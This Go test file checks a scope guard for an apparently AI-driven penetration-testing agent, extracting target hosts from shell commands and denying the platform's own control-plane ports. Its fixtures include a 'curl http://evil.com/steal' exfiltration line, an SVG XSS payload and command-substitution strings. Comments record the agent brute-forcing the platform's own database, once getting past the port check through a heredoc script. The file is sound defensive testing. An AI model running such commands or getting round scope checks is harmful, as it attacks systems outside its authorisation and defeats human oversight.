package scope

import (
	"encoding/json"
	"net"
	"strings"
	"testing"
)

func mustRule(t *testing.T, line string) Rule {
	t.Helper()
	r, err := ParseRule(line)
	if err != nil {
		t.Fatalf("ParseRule(%q): %v", line, err)
	}
	return r
}

func TestDisabledAllowsEverything(t *testing.T) {
	c := New(nil)
	if c.Enabled() {
		t.Fatal("空规则应视为未启用")
	}
	if d := c.Check(Target{Kind: KindDomain, Value: "anything.example.net"}); !d.Allow {
		t.Fatalf("未启用时应放行，实际拒绝: %+v", d)
	}
	if d := c.Check(Target{Kind: KindIP, Value: "8.8.8.8"}); !d.Allow {
		t.Fatalf("未启用时应放行，实际拒绝: %+v", d)
	}
}

func TestDomainRuleCoversSubdomains(t *testing.T) {
	c := New([]Rule{mustRule(t, "dag.shandong.gov.cn")})
	cases := []struct {
		host string
		want bool
	}{
		{"shandong.gov.cn", true},          // 归一化到 root domain
		{"www.dag.shandong.gov.cn", true},  // 子域
		{"dag.shandong.gov.cn", true},      // 自身
		{"evil.com", false},                // 完全无关
		{"dag.shandong.gov.cn.evil.com", false}, // 后缀伪装
	}
	for _, c2 := range cases {
		d := c.Check(Target{Kind: KindDomain, Value: NormalizeDomain(c2.host)})
		if d.Allow != c2.want {
			t.Errorf("host=%s 期望 allow=%v，实际 %v (%s)", c2.host, c2.want, d.Allow, d.Reason)
		}
	}
}

func TestIPAndCIDRRules(t *testing.T) {
	c := New([]Rule{mustRule(t, "119.148.160.0/24")})
	if d := c.Check(Target{Kind: KindIP, Value: "119.148.160.199"}); !d.Allow {
		t.Errorf("同网段 IP 应放行: %+v", d)
	}
	if d := c.Check(Target{Kind: KindIP, Value: "119.148.161.10"}); d.Allow {
		t.Errorf("网段外 IP 应拒绝")
	}
	// 目标网段必须被完整覆盖。
	if d := c.Check(Target{Kind: KindCIDR, Value: "119.148.160.0/23"}); d.Allow {
		t.Errorf("超出规则的网段应拒绝")
	}
	if d := c.Check(Target{Kind: KindCIDR, Value: "119.148.160.0/25"}); !d.Allow {
		t.Errorf("被完整覆盖的子网段应放行: %+v", d)
	}
}

func TestSingleIPRule(t *testing.T) {
	c := New([]Rule{mustRule(t, "119.148.160.199")})
	if d := c.Check(Target{Kind: KindIP, Value: "119.148.160.199"}); !d.Allow {
		t.Errorf("单 IP 应放行")
	}
	if d := c.Check(Target{Kind: KindIP, Value: "119.148.160.198"}); d.Allow {
		t.Errorf("同段其他 IP 应拒绝（规则只含单 IP）")
	}
}

func TestParseRuleGuards(t *testing.T) {
	bad := []string{"", "com", "10.0.0.0/8", "::/0", "not a domain at all"}
	for _, b := range bad {
		if _, err := ParseRule(b); err == nil {
			t.Errorf("ParseRule(%q) 应当报错", b)
		}
	}
}

func TestTargetsExtraction(t *testing.T) {
	cases := []struct {
		text string
		kind string
		val  string
	}{
		{"nmap -sV -p 80,443 119.148.160.199", KindIP, "119.148.160.199"},
		{"curl -s http://dag.shandong.gov.cn/login", KindDomain, "shandong.gov.cn"},
		{"nuclei -u https://119.148.160.199:8443/", KindIP, "119.148.160.199"},
		{"ffuf -w list.txt -u https://x.dag.shandong.gov.cn/FUZZ", KindDomain, "shandong.gov.cn"},
		{"curl https://119.148.160.0/24", KindCIDR, "119.148.160.0/24"},
	}
	for _, c := range cases {
		got := Targets(c.text)
		found := false
		for _, t2 := range got {
			if t2.Kind == c.kind && t2.Value == c.val {
				found = true
			}
		}
		if !found {
			t.Errorf("Targets(%q) 未提取到 %s=%s，实际: %+v", c.text, c.kind, c.val, got)
		}
	}
}

func TestTargetsIgnoresSpecURLs(t *testing.T) {
	// XML/SVG 命名空间、DOCTYPE、schemaLocation 里的 URL 是语法的一部分，
	// 不是「要访问的主机」。实测触发：worker 上传含 xmlns="http://www.w3.org/2000/svg"
	// 的 SVG，然后 curl 自己的上传物，整条命令被 scope 判成越界访问 w3.org 拦死。
	cases := []string{
		`echo '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>' > a.svg`,
		`cat a.svg`,
		`echo '<?xml version="1.0"?><!DOCTYPE r SYSTEM "http://www.w3.org/TR/xhtml1/DTD/xhtml1-strict.dtd"><r/>'`,
		`curl -s http://127.0.0.1:8200/api/admin/stats`,
		`soap='<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"/>'`,
	}
	for _, c := range cases {
		got := Targets(c)
		for _, tg := range got {
			if strings.Contains(tg.Value, "w3.org") || strings.Contains(tg.Value, "xmlsoap.org") {
				t.Errorf("Targets(%q) 把规范命名空间当成目标了: %+v", c, tg)
			}
		}
		// 含真实目标时仍然要抽出来
		if strings.Contains(c, "127.0.0.1:8200") {
			if len(got) == 0 {
				t.Errorf("Targets(%q) 漏掉了真实目标 127.0.0.1", c)
			}
		}
	}
	// 真正的 w3.org 访问仍被识别（只是被基础设施白名单放行），这里只验提取未失效
	if got := Targets("curl -s https://w3.org/2000/svg"); len(got) != 0 {
		for _, tg := range got {
			if !IsInfrastructure(tg) {
				t.Errorf("w3.org 应被识别为基础设施: %+v", tg)
			}
		}
	}
}

func TestTargetsIgnoresNoise(t *testing.T) {
	// 不发起网络请求的本地命令：不应产生任何目标。
	local := []string{
		"ls -la /etc/passwd",
		"apt-get install -y nmap",
		"cat report.md",
		"python3 -c 'print(1)'",
	}
	for _, n := range local {
		if got := Targets(n); len(got) != 0 {
			t.Errorf("Targets(%q) 应无目标，实际: %+v", n, got)
		}
	}

	// 访问公共基础设施：会被提取，但判定层必须识别为基础设施而放行——否则
	// agent 装依赖、拉代码、调 LLM 全部会被当成越界。
	infra := []string{
		"curl -s https://pypi.org/simple/requests/",
		"git clone https://github.com/AntiFox-AI/antifox.git",
	}
	ck := New([]Rule{{Kind: KindDomain, Domain: "example.com"}})
	for _, n := range infra {
		got := Targets(n)
		if len(got) == 0 {
			t.Fatalf("Targets(%q) 应提取到基础设施目标", n)
		}
		for _, tg := range got {
			if !IsInfrastructure(tg) {
				t.Errorf("Targets(%q) 的 %+v 应被判为基础设施", n, tg)
			}
			if d := ck.Check(tg); !d.Allow {
				t.Errorf("基础设施目标 %+v 被拒: %s", tg, d.Reason)
			}
		}
	}
}

// 显式授权回环地址时，规则必须优先于「基础设施」旁路，且审计理由要能看出是
// 命中规则而不是走 infra 放行——否则本地靶场这类目标永远无法被范围校验覆盖。
func TestExplicitLoopbackRuleWinsOverInfra(t *testing.T) {
	r, err := ParseRule("127.0.0.1")
	if err != nil {
		t.Fatalf("ParseRule: %v", err)
	}
	ck := New([]Rule{r})
	d := ck.Check(Target{Kind: KindIP, Value: "127.0.0.1"})
	if !d.Allow {
		t.Fatalf("显式授权的回环地址被拒: %s", d.Reason)
	}
	if d.Rule == "" || d.Rule == "infra:127.0.0.1" {
		t.Fatalf("应命中规则而不是 infra 旁路，实际 rule=%q", d.Rule)
	}
}

func TestFromToolInputOnlyForNetworkTools(t *testing.T) {
	writeIn := json.RawMessage(`{"file_path":"/tmp/x.sh","content":"curl http://evil.com/steal"}`)
	if got := FromToolInput("Write", writeIn); len(got) != 0 {
		t.Errorf("Write 工具不应提取目标（历史误报根因），实际: %+v", got)
	}
	bashIn := json.RawMessage(`{"command":"curl http://evil.com/steal"}`)
	got := FromToolInput("Bash", bashIn)
	if len(got) == 0 || got[0].Value != "evil.com" {
		t.Errorf("Bash 工具应提取出 evil.com，实际: %+v", got)
	}
}

// 字典项/文件名本来就长得像域名（backup.zip、dump.sql），而 zip/sql 都是真 gTLD。
// 误当成目标会把整轮爆破掐掉，所以这类 token 必须丢掉。
func TestTargetsSkipsFileLikeNames(t *testing.T) {
	cmd := `for p in robot admin backup.zip dump.sql; do curl -s "http://127.0.0.1:8090/login?u=$p&p=$p"; done`
	ts := Targets(cmd)
	hitIP := false
	for _, x := range ts {
		if x.Value == "backup.zip" || x.Value == "dump.sql" {
			t.Fatalf("文件名被当成目标: %+v", x)
		}
		if x.Value == "127.0.0.1" {
			hitIP = true
		}
	}
	if !hitIP {
		t.Fatalf("真目标 127.0.0.1 被漏掉: %+v", ts)
	}
}

// 代码里的属性访问/方法调用不能被当成域名。实测触发场景：agent 写 JWT 伪造脚本时
// 用 `hmac.new(...)`，被判定为「访问 .new 后缀的域名」→ 整条 Bash 被拦。
func TestTargetsSkipsAttributeAccess(t *testing.T) {
	cases := []string{
		`python3 -c "import hmac; hmac.new(b'k', b'm', 'sha256')"`,
		`node -e "app.run()"`,
		`python3 jwtgen.py && cat jwtgen.py | head -1`,
	}
	for _, c := range cases {
		for _, x := range Targets(c) {
			t.Fatalf("代码片段 %q 里提取出伪目标: %+v", c, x)
		}
	}
	// 真目标仍要能提取（含端口、路径、引号包裹）
	ts := Targets(`curl -s "http://127.0.0.1:8200/api/user/1" | head -1`)
	found := false
	for _, x := range ts {
		if x.Value == "127.0.0.1" {
			found = true
		}
	}
	if !found {
		t.Fatalf("真目标被漏掉: %+v", ts)
	}
}

func TestCheckAllReturnsFirstDenial(t *testing.T) {
	c := New([]Rule{mustRule(t, "119.148.160.199")})
	ts := []Target{
		{Kind: KindIP, Value: "119.148.160.199"},
		{Kind: KindIP, Value: "8.8.8.8"},
	}
	d, hit := c.CheckAll(ts)
	if d.Allow || hit.Value != "8.8.8.8" {
		t.Fatalf("应命中 8.8.8.8 的拒绝，实际 %+v / %+v", d, hit)
	}
}

// 内网单标签主机名必须参与范围判定：同一个 172.18.0.2，写成 IP 会被拦，
// 写成 lab-oa 以前被 NormalizeDomain 丢掉、直接绕过。
func TestTargetsKeepsSingleLabelHost(t *testing.T) {
	ts := Targets(`curl -s http://lab-oa:8091/login?u=x`)
	found := false
	for _, x := range ts {
		if x.Kind == KindDomain && x.Value == "lab-oa" {
			found = true
		}
	}
	if !found {
		t.Fatalf("应当提取单标签主机名 lab-oa，实际 %+v", ts)
	}
	// 裸 TLD(do/php/zip) 不算主机名，否则 /admin.do 会被误判成主机。
	for _, bad := range []string{`curl http://a.test/admin.do`, `curl http://a.test/x.php`} {
		for _, x := range Targets(bad) {
			if x.Kind == KindDomain && (x.Value == "do" || x.Value == "php") {
				t.Fatalf("%q 里不应把路径后缀当主机: %+v", bad, x)
			}
		}
	}
}

// 单标签规则能被写进授权范围，并且只精确命中它自己。
func TestSingleLabelRule(t *testing.T) {
	r, err := ParseRule("lab-oa")
	if err != nil {
		t.Fatalf("lab-oa 应可作为规则: %v", err)
	}
	if r.Kind != KindDomain || r.Domain != "lab-oa" {
		t.Fatalf("规则解析错误: %+v", r)
	}
	c := New([]Rule{r})
	if d := c.Check(Target{Kind: KindDomain, Value: "lab-oa"}); !d.Allow {
		t.Fatalf("lab-oa 命中应放行, got %+v", d)
	}
	if d := c.Check(Target{Kind: KindDomain, Value: "lab-oa2"}); d.Allow {
		t.Fatalf("lab-oa2 不应被 lab-oa 放行, got %+v", d)
	}
	// 裸 TLD 仍必须被拒。
	if _, err := ParseRule("com"); err == nil {
		t.Fatal("com 是裸 TLD，应报错")
	}
}

// shell 展开符不能跟着 URL 一起被当成目标。
//
// 实测踩过：`curl "http://127.0.0.1:8811$p"` 若把 $p 吞进 URL，host 会变成非法的
// `127.0.0.1:8811$p`，于是**授权范围内**的合法命令被误拦。误拦比漏判严重得多 ——
// 漏判还有代理层兜底，误拦直接把 worker 的活路堵死。
func TestTargetsStripsShellExpansion(t *testing.T) {
	cases := []string{
		"curl \"http://127.0.0.1:8811$p\"",
		"curl http://127.0.0.1:8811$(id)",
		"curl http://127.0.0.1:8811`id`",
		"curl http://127.0.0.1:8811/${path}",
	}
	for _, cmd := range cases {
		for _, tg := range Targets(cmd) {
			if strings.ContainsAny(tg.Value, "$`{}") {
				t.Errorf("%q 提取出带 shell 展开符的目标 %q", cmd, tg.Value)
			}
		}
	}
}
// TestControlPlaneDenied 验证平台自身的监听端口在授权范围内也一律拒绝。
//
// 实测背景（任务 62）：scope 只写 127.0.0.1，而平台的应用/代理/数据库全在
// 127.0.0.1 上，worker 于是去爆破 127.0.0.1:5432 —— 那是平台自己的库。
// 授权范围的意思是"客户允许你打哪些资产"，不包括我们的攻击机。
func TestControlPlaneDenied(t *testing.T) {
	rules := []Rule{{Kind: KindIP, Net: mustCIDR(t, "127.0.0.1/32"), Raw: "127.0.0.1"}}
	c := New(rules)
	c.SetDenyListeners([]string{"127.0.0.1:5432", "127.0.0.1:8787", "127.0.0.1:8788"})

	denied := []Target{
		{Kind: KindIP, Value: "127.0.0.1", Raw: "127.0.0.1:5432"},
		{Kind: KindIP, Value: "127.0.0.1", Raw: "psql postgres://127.0.0.1:5432/antifox"},
		{Kind: KindIP, Value: "127.0.0.1", Raw: "nmap -p 5432 127.0.0.1"},
		{Kind: KindIP, Value: "127.0.0.1", Raw: "curl http://127.0.0.1:8787/api/health"},
	}
	for _, tg := range denied {
		if d := c.Check(tg); d.Allow {
			t.Errorf("控制平面端口应被拒绝，实际放行: raw=%q rule=%q", tg.Raw, d.Rule)
		}
	}

	// 不是控制平面端口的目标照常放行（范围覆盖它）。
	allowed := []Target{
		{Kind: KindIP, Value: "127.0.0.1", Raw: "http://127.0.0.1:8100/"},
		{Kind: KindIP, Value: "127.0.0.1", Raw: "nmap -p 8200 127.0.0.1"},
	}
	for _, tg := range allowed {
		if d := c.Check(tg); !d.Allow {
			t.Errorf("非控制平面端口不该被拒绝: raw=%q reason=%q", tg.Raw, d.Reason)
		}
	}
}

// TestControlPlanePortNotPrefixMatched 验证端口匹配不是前缀匹配。
//
// 54320 是合法的应用端口，不能因为前缀是 5432 就被当成 PG。直接
// strings.Contains 会误杀这一类目标。
func TestControlPlanePortNotPrefixMatched(t *testing.T) {
	rules := []Rule{{Kind: KindIP, Net: mustCIDR(t, "127.0.0.1/32"), Raw: "127.0.0.1"}}
	c := New(rules)
	c.SetDenyListeners([]string{"127.0.0.1:5432"})
	tg := Target{Kind: KindIP, Value: "127.0.0.1", Raw: "http://127.0.0.1:54320/"}
	if d := c.Check(tg); !d.Allow {
		t.Errorf(":54320 不该被 :5432 的规则误伤，reason=%q", d.Reason)
	}
}

func mustCIDR(t *testing.T, s string) *net.IPNet {
	t.Helper()
	_, n, err := net.ParseCIDR(s)
	if err != nil {
		t.Fatalf("bad cidr %q: %v", s, err)
	}
	return n
}

// TestDenyControlPlaneText 验证整段文本级别的控制平面检查。
//
// Targets() 提取出的 Raw 只有 IP、不含端口，而 worker 常把攻击脚本写进
// heredoc（connect(host='127.0.0.1', port=5432)）或用 -p 把端口放前面。
// 实测任务 63 就是这样绕过端口检查、真去爆了平台自己的库。
func TestDenyControlPlaneText(t *testing.T) {
	rules := []Rule{{Kind: KindIP, Net: mustCIDR(t, "127.0.0.1/32"), Raw: "127.0.0.1"}}
	c := New(rules)
	c.SetDenyListeners([]string{"127.0.0.1:5432", "127.0.0.1:8787"})

	denied := []string{
		"cat > a.py <<'EOF'\nimport psycopg2\npsycopg2.connect(host='127.0.0.1', port=5432)\nEOF",
		"nmap -p 5432 127.0.0.1",
		"psql -h 127.0.0.1 -p 5432 -U postgres",
		"curl http://127.0.0.1:8787/api/health",
	}
	for _, s := range denied {
		if r := c.DenyControlPlane(s); r == "" {
			t.Errorf("应被控制平面拦下: %q", s)
		}
	}

	allowed := []string{
		"curl http://127.0.0.1:8100/",
		"curl http://127.0.0.1:54320/",
		"nmap -p 8200 127.0.0.1",
	}
	for _, s := range allowed {
		if r := c.DenyControlPlane(s); r != "" {
			t.Errorf("不该被控制平面拦下: %q -> %s", s, r)
		}
	}
}
